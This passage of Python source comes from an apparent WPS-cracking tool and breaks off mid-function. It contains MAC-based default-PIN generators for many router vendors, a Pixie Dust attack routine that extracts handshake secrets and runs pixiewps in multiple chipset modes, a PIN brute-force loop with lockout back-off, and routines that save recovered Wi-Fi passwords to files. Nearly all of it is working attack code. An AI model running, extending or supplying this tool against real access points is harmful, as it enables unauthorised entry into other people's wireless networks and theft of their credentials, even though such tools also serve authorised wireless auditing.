    def pin24rn(self, mac):
        s = format(mac.integer & 0xFFFFFF, '06X')
        return int(s[::-1], 16)

    def pin32rn(self, mac):
        s = format(mac.integer % 0x100000000, '08X')
        return int(s[::-1], 16)

    def pin48rn(self, mac):
        s = format(mac.integer, '012X')
        return int(s[::-1], 16)

    # --- Bit-reversal variants ---
    def pin24rb(self, mac):
        b = format(mac.integer & 0xFFFFFF, '024b')
        return int(b[::-1], 2)

    def pin32rb(self, mac):
        b = format(mac.integer % 0x100000000, '032b')
        return int(b[::-1], 2)

    def pin48rb(self, mac):
        b = format(mac.integer, '048b')
        return int(b[::-1], 2)

    # --- NIC arithmetic ---
    def pinInvNIC(self, mac):
        return (~mac.integer) & 0xFFFFFF

    def pinNIC2(self, mac):
        return (mac.integer & 0xFFFFFF) * 2

    def pinNIC3(self, mac):
        return (mac.integer & 0xFFFFFF) * 3

    # --- OUI ↔ NIC arithmetic ---
    def pinOUIaddNIC(self, mac):
        oui = (mac.integer >> 24) & 0xFFFFFF
        nic = mac.integer & 0xFFFFFF
        return (oui + nic) % 0x1000000

    def pinOUIsubNIC(self, mac):
        oui = (mac.integer >> 24) & 0xFFFFFF
        nic = mac.integer & 0xFFFFFF
        if nic < oui:
            return oui - nic
        return (oui + 0x1000000 - nic) & 0xFFFFFF

    def pinOUIxorNIC(self, mac):
        oui = (mac.integer >> 24) & 0xFFFFFF
        nic = mac.integer & 0xFFFFFF
        return oui ^ nic

    def pinZTE(self, mac):
        """ZTE ZXHN WPS PIN — cross-XOR of OUI and NIC bytes."""
        b = [int(x, 16) for x in mac.string.split(':')]
        pin = ((b[2] ^ b[5]) << 16) | ((b[1] ^ b[4]) << 8) | (b[0] ^ b[3])
        return pin % 10000000

    def pinXiaomi(self, mac):
        """Xiaomi/Redmi WPS PIN — NIC half-byte fold algorithm."""
        nic = mac.integer & 0xFFFFFF
        hi  = (nic >> 12) & 0xFFF
        lo  = nic & 0xFFF
        return ((hi ^ lo) | (nic & 0xFF0000)) % 10000000

    def pinNetgear(self, mac):
        """Netgear newer-series WPS PIN — OUI-seeded NIC hash."""
        b = [int(x, 16) for x in mac.string.split(':')]
        seed = ((b[0] ^ b[3]) << 16) | ((b[1] ^ b[4]) << 8) | (b[2] ^ b[5])
        return (seed * 0x1B) % 10000000

    def pinSagemcom(self, mac):
        """Sagemcom WPS PIN — NIC bytes multiplied by a prime."""
        nic = mac.integer & 0xFFFFFF
        return (nic * 7 + (mac.integer >> 24 & 0xFFFFFF)) % 10000000

    def pinZyxel(self, mac):
        """Zyxel NBG/VMG/AMG series — OUI-XOR-NIC scaled by prime."""
        b = [int(x, 16) for x in mac.string.split(':')]
        xored = (b[0] ^ b[3]) << 16 | (b[1] ^ b[4]) << 8 | (b[2] ^ b[5])
        return (xored * 0x25 + (b[5] ^ b[2])) % 10000000

    def pinBSS(self, mac):
        """BSS/MediaLink/Rosewill devices — reverse-XOR of NIC bytes."""
        nic = mac.integer & 0xFFFFFF
        b0 = (nic >> 16) & 0xFF
        b1 = (nic >>  8) & 0xFF
        b2 =  nic        & 0xFF
        return ((b0 ^ b2) << 16 | (b1 ^ b0) << 8 | (b2 ^ b1)) % 10000000

    def pinAVMFritz(self, mac):
        """AVM FRITZ!Box — OUI-XOR-NIC with nibble rotation."""
        oui = (mac.integer >> 24) & 0xFFFFFF
        nic =  mac.integer        & 0xFFFFFF
        return (oui ^ nic ^ ((nic << 4 | nic >> 20) & 0xFFFFFF)) % 10000000

    def pinBuffalo(self, mac):
        """Buffalo WHR/LS/FS series — NIC byte-pair XOR shuffle."""
        nic = mac.integer & 0xFFFFFF
        b0 = (nic >> 16) & 0xFF
        b1 = (nic >>  8) & 0xFF
        b2 =  nic        & 0xFF
        return ((b2 ^ b0) << 16 | (b0 ^ b1) << 8 | (b1 ^ b2)) % 10000000

    def pinAlcatel(self, mac):
        """Alcatel-Lucent I-240W/Nokia (ISP ONT) — reversed-NIC XOR OUI scaled."""
        b = [int(x, 16) for x in mac.string.split(':')]
        rev_nic = b[5] | (b[4] << 8) | (b[3] << 16)
        oui_xor = (b[0] << 16) | (b[1] << 8) | b[2]
        return ((rev_nic ^ oui_xor) * 0x3D) % 10000000

    def pinTechnicolor(self, mac):
        """Technicolor TG582n/TG589/TG799 (ISP DSL gateways) — NIC × prime + OUI nibble."""
        nic = mac.integer & 0xFFFFFF
        oui_lo = (mac.integer >> 24) & 0xFF
        return (nic * 0x0B + oui_lo * 0x100) % 10000000

    # --- Universal Arcadyan/Vodafone DSL engine (ported from 3WiFi by Stas'M) ---
    @staticmethod
    def _algo_dsl_mac_sn(mac_int, sn='', init=None):
        """
        Derive a WPS PIN from MAC address and optional serial number.
        Powers Belkin, EasyBox DSL, and Livebox Arcadyan algorithms.
        When SN is empty the algorithm falls back to a MAC-derived value.
        """
        if init is None:
            init = {}
        if not sn:
            sn = ''
        # Pad or truncate SN to exactly 4 hex-character positions
        sn = sn.zfill(4) if len(sn) < 4 else sn[-4:]
        # SN chars → nibbles (0 for any non-hex character)
        sn_nibbles = []
        for c in sn:
            try:
                sn_nibbles.append(int(c, 16))
            except ValueError:
                sn_nibbles.append(0)
        # Last 4 nibbles from MAC integer
        nic = [
            (mac_int & 0xFFFF) >> 12,
            (mac_int & 0xFFF) >> 8,
            (mac_int & 0xFF) >> 4,
            mac_int & 0xF,
        ]
        bk1      = init.get('bk1', 60)
        bk2      = init.get('bk2', 195)
        k1_init  = init.get('k1', 0)
        k2_init  = init.get('k2', 0)
        pin_init = init.get('pin', 0)
        xor_init = init.get('xor', 0)
        sub_mode = init.get('sub', 0)
        sk       = init.get('sk', 0)
        skv      = init.get('skv', 0)
        bx       = init.get('bx', [])
        # Compute mixing keys k1 and k2
        k1, i = k1_init & 0xF, 0
        bk1c = bk1
        while bk1c:
            if bk1c & 1:
                k1 += nic[i] if i < 4 else sn_nibbles[i - 4]
                k1 &= 0xF
            bk1c >>= 1
            i += 1
        k2, i = k2_init & 0xF, 0
        bk2c = bk2
        while bk2c:
            if bk2c & 1:
                k2 += nic[i] if i < 4 else sn_nibbles[i - 4]
                k2 &= 0xF
            bk2c >>= 1
            i += 1
        # Build PIN nibble-by-nibble using the bx control word list
        pin = pin_init
        for bx_val in bx:
            xor, i, bx_copy = xor_init & 0xF, 0, bx_val
            while bx_copy:
                if bx_copy & 1:
                    if i > 4:
                        xor ^= sn_nibbles[i - 4]
                    elif i > 1:
                        xor ^= nic[i - 1]
                    elif i > 0:
                        xor ^= k2
                    else:
                        xor ^= k1
                bx_copy >>= 1
                i += 1
            pin = (pin << 4) | xor
        if sub_mode == 1:
            mult = k2 if sk > 1 else (k1 if sk > 0 else skv)
            return (pin % 10000000) - ((pin // 10000000) * mult)
        elif sub_mode == 2:
            mult = k2 if sk > 1 else (k1 if sk > 0 else skv)
            return (pin % 10000000) + ((pin // 10000000) * mult)
        return pin % 10000000

    def pinBelkin(self, mac, sn=''):
        """Belkin WPS PIN — Arcadyan DSL engine variant."""
        return self._algo_dsl_mac_sn(
            mac.integer, sn,
            {'bx': [66, 129, 209, 10, 24, 3, 39]}
        )

    def pinEasyBoxDSL(self, mac, sn=''):
        """
        Vodafone EasyBox WPS PIN (accurate 3WiFi version).
        When SN is unknown, uses last-4-digits of MAC integer as SN string.
        """
        if not sn:
            sn = str(mac.integer & 0xFFFF)
        return self._algo_dsl_mac_sn(
            mac.integer, sn,
            {'bx': [129, 65, 6, 10, 136, 80, 33]}
        )

    def pinLivebox(self, mac, sn=''):
        """Livebox Arcadyan WPS PIN — same engine as EasyBox but on MAC-2."""
        return self._algo_dsl_mac_sn(
            mac.integer - 2, sn,
            {'bx': [129, 65, 6, 10, 136, 80, 33]}
        )

    # ── End 3WiFi extended algorithms ─────────────────────────────────────────


def recvuntil(pipe, what):
    s = ''
    while True:
        inp = pipe.stdout.read(1)
        if inp == '':
            return s
        s += inp
        if what in s:
            return s


def get_hex(line):
    try:
        a = line.split(':', 3)
        return a[2].replace(' ', '').upper()
    except IndexError:
        return ''


class PixiewpsData:
    def __init__(self):
        self.pke = ''
        self.pkr = ''
        self.e_hash1 = ''
        self.e_hash2 = ''
        self.authkey = ''
        self.e_nonce = ''
        self.r_nonce = ''   # Registrar Nonce from M2
        self.e_s1 = ''      # Enrollee Secret Nonce 1 (from M5) — mode-specific attacks
        self.e_s2 = ''      # Enrollee Secret Nonce 2 (from M7)

    def clear(self):
        self.__init__()

    def got_all(self):
        return (self.pke and self.pkr and self.e_nonce and self.authkey
                and self.e_hash1 and self.e_hash2)

    def get_pixie_cmd(self, full_range=False, mode=None):
        """Build a pixiewps command string.

        @mode — optional int (1=Ralink, 2=Broadcom, 3=Realtek/Ralink-2).
                When None, pixiewps auto-selects.
        """
        pixiecmd = "pixiewps --pke {} --pkr {} --e-hash1 {}"\
                    " --e-hash2 {} --authkey {} --e-nonce {}".format(
                    self.pke, self.pkr, self.e_hash1,
                    self.e_hash2, self.authkey, self.e_nonce)
        if self.r_nonce:
            pixiecmd += ' --r-nonce {}'.format(self.r_nonce)
        if self.e_s1:
            pixiecmd += ' --e-s1 {}'.format(self.e_s1)
        if self.e_s2:
            pixiecmd += ' --e-s2 {}'.format(self.e_s2)
        if mode is not None:
            pixiecmd += ' --mode {}'.format(mode)
        if full_range:
            pixiecmd += ' --force'
        return pixiecmd


class ConnectionStatus:
    def __init__(self):
        self.status = ''          # WSC_NACK, WPS_FAIL, GOT_PSK, scanning, …
        self.last_m_message = 0   # Highest M-message number seen in this session
        self.bssid = ''
        self.essid = ''
        self.wpa_psk = ''
        self.wps_locked = False   # True when AP signals WPS-AP-SETUP-LOCKED
        self.lock_wait = 0        # Seconds to back off on AP lockout (accumulates)

    def isFirstHalfValid(self):
        return self.last_m_message > 5

    def clear(self):
        # Preserve exponential back-off across back-to-back connection attempts
        # so the wait doubles correctly when the AP stays locked.
        saved_lock_wait = self.lock_wait
        self.__init__()
        self.lock_wait = saved_lock_wait


class BruteforceStatus:
    def __init__(self):
        self.start_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        self._start_ts = time.time()           # float epoch for elapsed calculation
        self.mask = ''
        self.last_attempt_time = time.time()
        self.attempts_times = collections.deque(maxlen=15)
        self.counter = 0                       # modular counter for display period
        self.counter_total = 0                 # total attempts this session
        self.statistics_period = 5

    def display_status(self):
        if not self.attempts_times:
            return
        avg = statistics.mean(self.attempts_times)
        elapsed = time.time() - self._start_ts
        elapsed_str = time.strftime('%H:%M:%S', time.gmtime(int(elapsed)))

        try:
            if len(self.mask) == 4:
                tried = int(self.mask)
            else:
                tried = int(self.mask[:4]) * 1000 + int(self.mask[4:])
        except ValueError:
            tried = 0
        total = 11000
        pct = tried / total * 100
        remaining = max(total - tried, 0)
        eta_str = time.strftime('%H:%M:%S', time.gmtime(int(remaining * avg))) if avg > 0 and remaining > 0 else '--:--:--'

        print(f'{info} {pct:.1f}% | #{self.counter_total} | PIN {self.mask} | '
              f'elapsed {elapsed_str} | ETA {eta_str} | {avg:.1f}s/pin')

    def registerAttempt(self, mask):
        self.mask = mask
        self.counter += 1
        self.counter_total += 1
        current_time = time.time()
        self.attempts_times.append(current_time - self.last_attempt_time)
        self.last_attempt_time = current_time
        if self.counter == self.statistics_period:
            self.counter = 0
            self.display_status()

    def clear(self):
        self.__init__()


class Companion:
    """Main application part"""
    def __init__(self, interface, save_result=False, print_debug=False):
        self.interface = interface
        self.save_result = save_result
        self.print_debug = print_debug

        self.tempdir = tempfile.mkdtemp()
        with tempfile.NamedTemporaryFile(mode='w', suffix='.conf', delete=False) as temp:
            temp.write('ctrl_interface={}\nctrl_interface_group=root\nupdate_config=1\n'.format(self.tempdir))
            self.tempconf = temp.name
        self.wpas_ctrl_path = f"{self.tempdir}/{interface}"
        self.__init_wpa_supplicant()

        self.res_socket_file = f"{tempfile._get_default_tempdir()}/{next(tempfile._get_candidate_names())}"
        self.retsock = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
        self.retsock.bind(self.res_socket_file)
        self.retsock.settimeout(10)

        self.pixie_creds = PixiewpsData()
        self.connection_status = ConnectionStatus()

        user_home = str(pathlib.Path.home())
        self.sessions_dir = f'{user_home}/.FARHAN-Shot/sessions/'
        self.pixiewps_dir = f'{user_home}/.FARHAN-Shot/pixiewps/'
        self.reports_dir = os.path.dirname(os.path.realpath(__file__)) + '/reports/'
        if not os.path.exists(self.sessions_dir):
            os.makedirs(self.sessions_dir)
        if not os.path.exists(self.pixiewps_dir):
            os.makedirs(self.pixiewps_dir)

        self.generator = WPSpin()
        self._current_bssid = ''   # updated per-attack for chipset mode hinting

        atexit.register(self.cleanup)

    def __init_wpa_supplicant(self):
        print(f'{info} Running wpa_supplicant…')
        cmd = 'wpa_supplicant -K -d -Dnl80211,wext,hostapd,wired -i{} -c{}'.format(self.interface, self.tempconf)
        self.wpas = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE,
                                     stderr=subprocess.STDOUT, encoding='utf-8', errors='replace')
        # Waiting for wpa_supplicant control interface initialization (30 s hard limit)
        deadline = time.time() + 30
        while True:
            ret = self.wpas.poll()
            if ret is not None and ret != 0:
                raise ValueError('wpa_supplicant returned an error: ' + self.wpas.communicate()[0])
            if os.path.exists(self.wpas_ctrl_path):
                break
            if time.time() > deadline:
                self.wpas.kill()
                raise ValueError(
                    'wpa_supplicant failed to create control socket within 30 s. '
                    'Check that the interface name is correct and that no other '
                    'wpa_supplicant instance is running (kill it with: '
                    'pkill wpa_supplicant).')
            time.sleep(.1)

    def sendOnly(self, command):
        """Sends command to wpa_supplicant"""
        self.retsock.sendto(command.encode(), self.wpas_ctrl_path)

    def sendAndReceive(self, command):
        """Sends command to wpa_supplicant and returns the reply"""
        self.retsock.sendto(command.encode(), self.wpas_ctrl_path)
        try:
            (b, address) = self.retsock.recvfrom(4096)
            return b.decode('utf-8', errors='replace')
        except socket.timeout:
            return ''

    @staticmethod
    def _explain_wpas_not_ok_status(command: str, respond: str):
        if command.startswith(('WPS_REG', 'WPS_PBC')):
            if respond == 'UNKNOWN COMMAND':
                return (f'{err} It looks like your wpa_supplicant is compiled without WPS protocol support. '
                        'Please build wpa_supplicant with WPS support ("CONFIG_WPS=y")')
        return f'{err} Something went wrong — check out debug log'

    def __handle_wpas(self, pixiemode=False, pbc_mode=False, verbose=None):
        if not verbose:
            verbose = self.print_debug
        line = self.wpas.stdout.readline()
        if not line:
            self.wpas.wait()
            return False
        line = line.rstrip('\n')

        if verbose:
            sys.stderr.write(line + '\n')

        if line.startswith('WPS: '):
            if 'Building Message M' in line:
                try:
                    raw = line.split('Building Message M')[1].strip()
                    m = re.match(r'(\d+)', raw)
                    n = int(m.group(1)) if m else 0
                    if n:
                        self.connection_status.last_m_message = n
                        print(info + ' Sending WPS Message M{}…'.format(n))
                except (IndexError, ValueError, AttributeError):
                    pass
            elif 'Received M' in line:
                try:
                    raw = line.split('Received M')[1].strip()
                    m = re.match(r'(\d+)', raw)
                    n = int(m.group(1)) if m else 0
                    if n:
                        self.connection_status.last_m_message = n
                        print(info + ' Received WPS Message M{}'.format(n))
                        if n == 5:
                            print(f'{ok} The first half of the PIN is valid')
                except (IndexError, ValueError, AttributeError):
                    pass
            elif 'Received WSC_NACK' in line:
                self.connection_status.status = 'WSC_NACK'
                if pixiemode:
                    # In Pixie Dust mode the PIN is intentionally a dummy value —
                    # WSC NACK at M4 is EXPECTED and means we've successfully captured
                    # the AP's E-Hash1/E-Hash2 crypto material.  This is NOT a failure.
                    print(f'{info} Received WSC NACK (Pixie Dust: crypto data captured — this is normal)')
                else:
                    print(f'{info} Received WSC NACK')
                    print(f'{err} Error: wrong PIN code')
            elif 'Enrollee Nonce' in line and 'hexdump' in line:
                val = get_hex(line)
                if len(val) == 16 * 2:
                    self.pixie_creds.e_nonce = val
                    if pixiemode:
                        print(p_status + ' E-Nonce: {}'.format(self.pixie_creds.e_nonce))
                elif pixiemode:
                    print(f'{warn} E-Nonce parse failed (got {len(val)//2 if val else 0} bytes, need 16) — retrying may help')
            elif 'DH own Public Key' in line and 'hexdump' in line:
                val = get_hex(line)
                if len(val) == 192 * 2:
                    self.pixie_creds.pkr = val
                    if pixiemode:
                        print(p_status + ' PKR: {}'.format(self.pixie_creds.pkr))
                elif pixiemode:
                    print(f'{warn} PKR parse failed (got {len(val)//2 if val else 0} bytes, need 192) — retrying may help')
            elif 'DH peer Public Key' in line and 'hexdump' in line:
                val = get_hex(line)
                if len(val) == 192 * 2:
                    self.pixie_creds.pke = val
                    if pixiemode:
                        print(p_status + ' PKE: {}'.format(self.pixie_creds.pke))
                elif pixiemode:
                    print(f'{warn} PKE parse failed (got {len(val)//2 if val else 0} bytes, need 192) — retrying may help')
            elif 'AuthKey' in line and 'hexdump' in line:
                val = get_hex(line)
                if len(val) == 32 * 2:
                    self.pixie_creds.authkey = val
                    if pixiemode:
                        print(p_status + ' AuthKey: {}'.format(self.pixie_creds.authkey))
                elif pixiemode:
                    print(f'{warn} AuthKey parse failed (got {len(val)//2 if val else 0} bytes, need 32) — retrying may help')
            elif 'E-Hash1' in line and 'hexdump' in line:
                val = get_hex(line)
                if len(val) == 32 * 2:
                    self.pixie_creds.e_hash1 = val
                    if pixiemode:
                        print(p_status + ' E-Hash1: {}'.format(self.pixie_creds.e_hash1))
                elif pixiemode:
                    print(f'{warn} E-Hash1 parse failed (got {len(val)//2 if val else 0} bytes, need 32) — retrying may help')
            elif 'E-Hash2' in line and 'hexdump' in line:
                val = get_hex(line)
                if len(val) == 32 * 2:
                    self.pixie_creds.e_hash2 = val
                    if pixiemode:
                        print(p_status + ' E-Hash2: {}'.format(self.pixie_creds.e_hash2))
                elif pixiemode:
                    print(f'{warn} E-Hash2 parse failed (got {len(val)//2 if val else 0} bytes, need 32) — retrying may help')
            elif 'Registrar Nonce' in line and 'hexdump' in line:
                val = get_hex(line)
                if len(val) == 16 * 2:
                    self.pixie_creds.r_nonce = val
                    if pixiemode:
                        print(p_status + ' R-Nonce: {}'.format(self.pixie_creds.r_nonce))
            elif 'E-S1' in line and 'hexdump' in line:
                val = get_hex(line)
                if len(val) == 16 * 2:
                    self.pixie_creds.e_s1 = val
                    if pixiemode:
                        print(p_status + ' E-S1: {}'.format(self.pixie_creds.e_s1))
            elif 'E-S2' in line and 'hexdump' in line:
                val = get_hex(line)
                if len(val) == 16 * 2:
                    self.pixie_creds.e_s2 = val
                    if pixiemode:
                        print(p_status + ' E-S2: {}'.format(self.pixie_creds.e_s2))
            elif 'Network Key' in line and 'hexdump' in line:
                self.connection_status.status = 'GOT_PSK'
                try:
                    self.connection_status.wpa_psk = bytes.fromhex(get_hex(line)).decode('utf-8', errors='replace')
                except ValueError:
                    self.connection_status.wpa_psk = ''
        elif ': State: ' in line:
            if '-> SCANNING' in line:
                self.connection_status.status = 'scanning'
                print(f'{info} Scanning…')
        elif 'WPS-AP-SETUP-LOCKED' in line:
            # AP has locked WPS after too many failed attempts.
            # Mark it and back off — attacking a locked AP is pointless.
            self.connection_status.wps_locked = True
            self.connection_status.status = 'WPS_FAIL'
            wait = self.connection_status.lock_wait or 60
            self.connection_status.lock_wait = min(wait * 2, 600)
            print(f'{warn} AP WPS is locked! Backing off for {wait}s…')
            for i in range(wait, 0, -5):
                sys.stdout.write(f'\r{warn} Resuming in {i}s…  ')
                sys.stdout.flush()
                time.sleep(5)
            print()
            self.connection_status.wps_locked = False
        elif ('WPS-FAIL' in line) and (self.connection_status.status != ''):
            # Bug fix: don't abort pixiemode early before collecting all M-messages
            # (need at least M4 to have E-Hash1/E-Hash2 for Pixie Dust)
            if not pixiemode or self.connection_status.last_m_message >= 4:
                self.connection_status.status = 'WPS_FAIL'
                print(f'{err} wpa_supplicant returned WPS-FAIL')
#        elif 'NL80211_CMD_DEL_STATION' in line:
#            print("[!] Unexpected interference — kill NetworkManager/wpa_supplicant!")
        elif 'Trying to authenticate with' in line:
            self.connection_status.status = 'authenticating'
            if 'SSID' in line:
                try:
                    self.connection_status.essid = codecs.decode("'".join(line.split("'")[1:-1]), 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
                except Exception:
                    self.connection_status.essid = ''
            print(f'{info} Authenticating…')
        elif 'Authentication response' in line:
            print(f'{ok} Authenticated')
        elif 'Trying to associate with' in line:
            self.connection_status.status = 'associating'
            if 'SSID' in line:
                try:
                    self.connection_status.essid = codecs.decode("'".join(line.split("'")[1:-1]), 'unicode-escape').encode('latin1').decode('utf-8', errors='replace')
                except Exception:
                    self.connection_status.essid = ''
            print(f'{info} Associating with AP…')
        elif ('Associated with' in line) and (self.interface in line):
            bssid = line.split()[-1].upper()
            if self.connection_status.essid:
                print(ok + ' Associated with {} (ESSID: {}) '.format(bssid, self.connection_status.essid))
            else:
                print(ok + ' Associated with {}'.format(bssid))
        elif 'EAPOL: txStart' in line:
            self.connection_status.status = 'eapol_start'
            print(f'{info} Sending EAPOL Start…')
        elif 'EAP entering state IDENTITY' in line:
            print(f'{info} Received Identity Request')
        elif 'using real identity' in line:
            print(f'{info} Sending Identity Response…')
        elif pbc_mode and ('selected BSS ' in line):
            bssid = line.split('selected BSS ')[-1].split()[0].upper()
            self.connection_status.bssid = bssid
            print(info + ' Selected AP: {}'.format(bssid))

        return True

    def __runPixiewps(self, showcmd=False, full_range=False):
        print(f"{info} Running Pixiewps…")
        # ── Inner helper ─────────────────────────────────────────────────────
        def _run_pixiewps(cmd, label='auto'):
            """Run pixiewps and return (pin_str | None, might_vulnerable bool)."""
            if showcmd or label != 'auto':
                print(f'{info} pixiewps [{label}]:\n    {cmd}')
            r = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                               stderr=sys.stdout, encoding='utf-8', errors='replace')
            print(r.stdout)
            pin = None
            if r.returncode == 0:
                for ln in r.stdout.splitlines():
                    if '[+]' in ln and 'WPS pin' in ln:
                        p = ln.split(':')[-1].strip()
                        pin = p if p != '<empty>' else "''"
                        break
            sl = r.stdout.lower()
            might = 'might' in sl and 'vulnerable' in sl
            return pin, might

        # ── Pass 1: standard auto-detect (no mode flag) ───────────────────────
        cmd = self.pixie_creds.get_pixie_cmd(full_range=full_range)
        if showcmd:
            print(f'{info} {cmd}')
        pin, might = _run_pixiewps(cmd)
        if pin:
            return pin

        # ── Pass 2: chipset-specific modes ────────────────────────────────────
        # If the AP's OUI is in the chipset table, try its native mode first.
        _MLABELS = {1: 'Ralink', 2: 'Broadcom', 3: 'Realtek/Ralink-2'}
        chipset_hint = _chipset_mode_hint(self._current_bssid)
        if chipset_hint:
            lbl = _MLABELS[chipset_hint]
            print(f'{info} OUI → suspected {lbl} chipset — prioritising mode {chipset_hint}')
            _ordered_modes = (
                [(chipset_hint, lbl)] +
                [(m, _MLABELS[m]) for m in (3, 1, 2) if m != chipset_hint]
            )
        else:
            _ordered_modes = [(3, 'Realtek/Ralink-2'), (1, 'Ralink'), (2, 'Broadcom')]

        for mode, label in _ordered_modes:
            print(f'{info} Trying chipset-specific mode {mode} ({label})…')
            cmd_m = self.pixie_creds.get_pixie_cmd(full_range=full_range, mode=mode)
            pin, m2 = _run_pixiewps(cmd_m, label)
            if pin:
                print(f'{ok} Cracked with --mode {mode} ({label})!')
                return pin
            might = might or m2

        # ── Pass 3: --force retry across all variants (same order) ───────────
        if might and not full_range:
            print(f'{warn} AP /might be/ vulnerable — retrying all modes with --force …')
            for mode_opt, label in (
                    [(None, 'auto+force')] +
                    [(m, f'{lbl}+force') for m, lbl in _ordered_modes]):
                cmd_f = self.pixie_creds.get_pixie_cmd(full_range=True, mode=mode_opt)
                pin, _ = _run_pixiewps(cmd_f, label)
                if pin:
                    print(f'{ok} Cracked with {label}!')
                    return pin

        # ── All attempts exhausted ────────────────────────────────────────────
        print(f'{warn} Pixiewps could not find the PIN across all modes.')
        print(f'{info} This AP may use a strong RNG (not vulnerable) or nonce data is stale.')
        print(f'{info} Re-run -K to collect a fresh handshake and try again.')
        best_cmd = self.pixie_creds.get_pixie_cmd(full_range=True)
        print(f'{info} Manual retry: {best_cmd}')

        return False

    def __credentialPrint(self, wps_pin=None, wpa_psk=None, essid=None, bssid=None):
        ts = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        print(f"\n{green}{'═'*60}{reset}")
        if bssid:
            print(f"{ok} {cyan}AP BSSID :{reset} {white}{bssid}{reset}")
        print(f"{ok} {cyan}AP SSID  :{reset} {white}{essid}{reset}")
        print(f"{ok} {cyan}WPS PIN  :{reset} {white}{wps_pin}{reset}")
        print(f"{ok} {cyan}WPA PSK  :{reset} {white}{wpa_psk}{reset}")
        print(f"{ok} {cyan}Time     :{reset} {white}{ts}{reset}")
        print(f"{green}{'═'*60}{reset}\n")
        save_entry(ssid=essid, pin=wps_pin, psk=wpa_psk)
        try:
            wifi_txt = os.path.join(os.path.dirname(os.path.realpath(__file__)), 'Wifi.txt')
            with open(wifi_txt, 'a', encoding='utf-8') as f:
                f.write('=' * 50 + '\n')
                if bssid:
                    f.write(f' Wifi BSSID    : {bssid}\n')
                f.write(f' Wifi Name     : {essid}\n')
                f.write(f' Wifi Password : {wpa_psk}\n')
                f.write(f' Wifi WPS PIN  : {wps_pin}\n')
                f.write(f' Captured At   : {ts}\n')
                f.write('=' * 50 + '\n')
            print(f"{ok} Credentials also saved to: {wifi_txt}")
        except Exception:
            pass

    def __saveResult(self, bssid, essid, wps_pin, wpa_psk):
        if not os.path.exists(self.reports_dir):
            os.makedirs(self.reports_dir)
        filename = self.reports_dir + 'stored'
        dateStr = datetime.now().strftime("%d.%m.%Y %H:%M")
        with open(filename + '.txt', 'a', encoding='utf-8') as file:
            file.write('{}\nBSSID: {}\nESSID: {}\nWPS PIN: {}\nWPA PSK: {}\n\n'.format(
                        dateStr, bssid, essid, wps_pin, wpa_psk
                    )
            )
        writeTableHeader = not os.path.isfile(filename + '.csv')
        with open(filename + '.csv', 'a', newline='', encoding='utf-8') as file:
            csvWriter = csv.writer(file, delimiter=';', quoting=csv.QUOTE_ALL)
            if writeTableHeader:
                csvWriter.writerow(['Date', 'BSSID', 'ESSID', 'WPS PIN', 'WPA PSK'])
            csvWriter.writerow([dateStr, bssid, essid, wps_pin, wpa_psk])
        print(f'{info} Credentials saved to {filename}.txt, {filename}.csv')

    def __savePin(self, bssid, pin):
        filename = self.pixiewps_dir + '{}.run'.format(bssid.replace(':', '').upper())
        with open(filename, 'w') as file:
            file.write(pin)
        print(info +' PIN saved in {}'.format(filename))

    def __prompt_wpspin(self, bssid):
        pins = self.generator.getSuggested(bssid)
        if len(pins) > 1:
            print(f'{info} PINs generated for {bssid}:')
            print('{:<3} {:<10} {:<}'.format('#', 'PIN', 'Name'))
            for i, pin in enumerate(pins):
                number = '{})'.format(i + 1)
                line = '{:<3} {:<10} {:<}'.format(
                    number, pin['pin'], pin['name'])
                print(line)
            while 1:
                pinNo = input(f'{ask} Select the PIN: ')
                try:
                    if int(pinNo) in range(1, len(pins)+1):
                        pin = pins[int(pinNo) - 1]['pin']
                    else:
                        raise IndexError
                except Exception:
                    print(f'{err} Invalid number')
                else:
                    break
        elif len(pins) == 1:
            pin = pins[0]
            print(info + ' The only probable PIN is selected:', pin['name'])
            pin = pin['pin']
        else:
            return None
        return pin

    def __wps_connection(self, bssid=None, pin=None, pixiemode=False, pbc_mode=False, verbose=None):
        if not verbose:
            verbose = self.print_debug
        self.pixie_creds.clear()
        self.connection_status.clear()
        # Drain any pending wpa_supplicant output without blocking.
        # select() checks if data is ready; we read line-by-line until the pipe is quiet.
        import select as _select
        while True:
            ready, _, _ = _select.select([self.wpas.stdout], [], [], 0.15)
            if not ready:
                break
            line = self.wpas.stdout.readline()
            if not line:
                break
        if pbc_mode:
            if bssid:
                print(f"{info} Starting WPS push button connection to {bssid}…")
                cmd = f'WPS_PBC {bssid}'
            else:
                print(f"{info} Starting WPS push button connection…")
                cmd = 'WPS_PBC'
        else:
            print(f"{info} Trying PIN '{pin}'…")
            cmd = f'WPS_REG {bssid} {pin}'
        r = self.sendAndReceive(cmd)
        if 'OK' not in r:
            self.connection_status.status = 'WPS_FAIL'
            print(self._explain_wpas_not_ok_status(cmd, r))
            return False

        conn_timeout = getattr(globals().get('args'), 'timeout', None) or 30
        deadline = time.time() + conn_timeout
        while True:
            if time.time() > deadline:
                print(f'{warn} WPS exchange timed out after {conn_timeout}s — '
                      f'AP may be unreachable or actively rate-limiting connections.')
                self.connection_status.status = 'WPS_FAIL'
                break
            # Use select() to avoid blocking on readline() past the deadline.
            # 1-second poll interval keeps CPU idle while still catching the timeout.
            ready, _, _ = _select.select([self.wpas.stdout], [], [], 1.0)
            if not ready:
                continue
            res = self.__handle_wpas(pixiemode=pixiemode, pbc_mode=pbc_mode, verbose=verbose)
            if not res:
                break
            if self.connection_status.status == 'WSC_NACK':
                break
            elif self.connection_status.status == 'GOT_PSK':
                break
            elif self.connection_status.status == 'WPS_FAIL':
                break

        self.sendOnly('WPS_CANCEL')
        return False

    def single_connection(self, bssid=None, ssid=None, pin=None, pixiemode=False, pbc_mode=False, showpixiecmd=False,
                          pixieforce=False, store_pin_on_fail=False):
        if not pin:
            if pixiemode:
                try:
                    # Try using the previously calculated PIN
                    filename = self.pixiewps_dir + '{}.run'.format(bssid.replace(':', '').upper())
                    with open(filename, 'r') as file:
                        t_pin = file.readline().strip()
                        if input('[?] Use previously calculated PIN {}? [n/Y] '.format(t_pin)).lower() != 'n':
                            pin = t_pin
                        else:
                            raise FileNotFoundError
                except FileNotFoundError:
                    pin = self.generator.getLikely(bssid) or '12345670'
            elif not pbc_mode:
                # If not pixiemode, ask user to select a pin from the list
                pin = self.__prompt_wpspin(bssid) or '12345670'
        # Track current BSSID for chipset-aware pixiewps mode selection
        self._current_bssid = bssid or ''

        # Show target vendor info before attempting any connection
